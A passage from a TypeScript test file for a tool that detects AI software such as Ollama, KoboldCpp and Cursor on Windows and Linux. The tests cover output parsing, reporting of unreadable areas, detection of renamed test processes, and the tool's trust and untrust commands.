    registry: [{ location: 'x', command: 'y' }], folders: [], tasks: [], services: [], programs: [{ name: 'Cursor', location: '"C:\\c"' }], apps: [],
  };
  const s = parseWindowsOutput(`\uFEFF${JSON.stringify(out)}`, T0);
  assert(s.processes.length === 1 && s.processes[0]?.product === 'Ollama', 'the PowerShell that looked is left out, and the maker\'s name is matched to its program');
  assert(s.failed.includes('startup') && s.startupAreas.unread.join() === 'task' && s.gaps.some((g) => /without administrator rights/.test(g)) && s.gaps.some((g) => /Scheduled tasks could not be read: Access denied/.test(g)), 'a part that failed is named');
  assert(s.installed[0]?.location === 'C:\\c' && s.dnsNames[0]?.name === 'claude.ai', 'quotes and case are cleaned');
  const { registry: _gone, ...less } = out;
  assert(parseWindowsOutput(JSON.stringify(less), T0).gaps.some((g) => /registry could not be read/.test(g)), 'a part without an answer counts as failed');
  let refused = 0;
  for (const bad of ['', 'null', '[]', '{"cmd":"S3CRET","x":@}']) try { parseWindowsOutput(bad, T0); } catch (err) { if (!/S3CRET/.test(String(err))) refused++; }
  assert(refused === 4, 'an unusable answer is an error, not an empty report');
}

async function testThisComputer(): Promise<void> {
  section('This computer');
  const windows = process.platform === 'win32';
  if (!windows && process.platform !== 'linux') {
    let refused = '';
    try { await collectSnapshot(); } catch (err) { refused = (err as Error).message; }
    assert(/supports Windows and Linux/.test(refused), 'another operating system is refused, not reported as empty');
    return;
  }
  // Not `sleep` on Linux: it can be one program for many commands, which refuses to run under another name.
  const source = windows ? path.join(process.env['SystemRoot'] ?? 'C:\\Windows', 'System32', 'PING.EXE') : process.execPath;
  const args = windows ? ['-n', '120', '127.0.0.1'] : ['-e', 'setTimeout(() => {}, 120000)'];
  const start = (name: string): ReturnType<typeof spawn> => {
    const file = path.join(root, windows ? `${name}.exe` : name);
    fs.copyFileSync(source, file);
    if (!windows) fs.chmodSync(file, 0o755);
    return spawn(file, args, { stdio: 'ignore' });
  };
  const children = [start('koboldcpp'), start('notes-helper')];
  try {
    await Promise.all(children.map((c) => new Promise<void>((done, fail) => { c.once('spawn', done); c.once('error', fail); })));
    const statePath = path.join(root, 'live.json');
    const [direct, cli] = await Promise.all([
      detectAi({ statePath, lookUpServices: false }),
      new Promise<{ status: number | null; out: string }>((done) => {
        const c = spawn(process.execPath, ['-r', 'ts-node/register/transpile-only', path.join(__dirname, 'bin', 'cli.ts'), '--json', 'detect', '--offline', '--no-save', '--state', path.join(root, 'cli.json')], { cwd: __dirname, stdio: ['ignore', 'pipe', 'inherit'] });
        let out = '';
        c.stdout.on('data', (d: Buffer) => { out += d.toString('utf8'); });
        c.on('close', (status) => done({ status, out }));
      }),
    ]);
    const mine = direct.findings.find((f) => f.title === 'KoboldCpp' && f.kind === 'running');
    assert(children.every((c) => c.exitCode === null && c.signalCode === null), 'both test programs still run');
    assert(mine !== undefined && mine.location?.includes(path.basename(root)) === true, 'a known tool that runs is found', JSON.stringify(direct.failed.concat(direct.gaps as never[])));
    assert(!direct.findings.some((f) => /notes-helper/.test(f.location ?? '')), 'the same program under an unknown name is not');
    assert(direct.limits.some((l) => /renamed/.test(l)), 'and the report says that it cannot see this');
    assert(direct.gaps.some((g) => /not looked up/.test(g)), 'without a lookup the report says so');
    assert(fs.existsSync(statePath), 'the check is remembered');
    const parsed = JSON.parse(cli.out) as DetectorReport;
    assert(cli.status === 0 && parsed.findings.some((f) => f.id === mine?.id), 'the command gives the same finding', JSON.stringify({ status: cli.status, mine, found: parsed.findings.map((f) => [f.id, f.title, f.kind, f.location]), gaps: parsed.gaps, failed: parsed.failed }));
    assert(!fs.existsSync(path.join(root, 'cli.json')), 'and writes nothing with --no-save');
    const id = mine?.id ?? '';
    const command = (...a: string[]): ReturnType<typeof spawnSync> => spawnSync(process.execPath, ['-r', 'ts-node/register/transpile-only', path.join(__dirname, 'bin', 'cli.ts'), 'detect', '--state', statePath, ...a], { cwd: __dirname, encoding: 'utf8' });
    assert(/Marked as yours: KoboldCpp/.test(String(command('trust', id).stdout)), 'detect trust, with --state before it');
    assert(/No longer marked/.test(String(command('untrust', id).stdout)), 'detect untrust');
    assert(command('trust', 'nope').status === 1, 'an unknown id ends with an error');
  } finally {
    await Promise.all(children.map((c) => new Promise<void>((done) => { if (c.exitCode !== null || c.pid === undefined) return done(); c.once('close', () => done()); c.kill(); })));
  }
}

async function main(): Promise<void> {
  try {
    testTools();
    testInstalled();
    testConnections();
    testStartup();
    testLinuxNames();
    testBlocked();
    testReport();
    testState();
    await testTrust();
    testParsers();
    await testThisComputer();
  } finally {
    fs.rmSync(root, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  }
  process.stdout.write(`\n${passed} passed, ${failed} failed\n`);
  for (const f of failures) process.stdout.write(`  - ${f}\n`);
  if (failed > 0) process.exit(1);
}

main().then(() => process.exit(0), (e) => { process.stdout.write(`  ✗ ${String((e as Error).stack ?? e)}\n`); process.exit(1); });
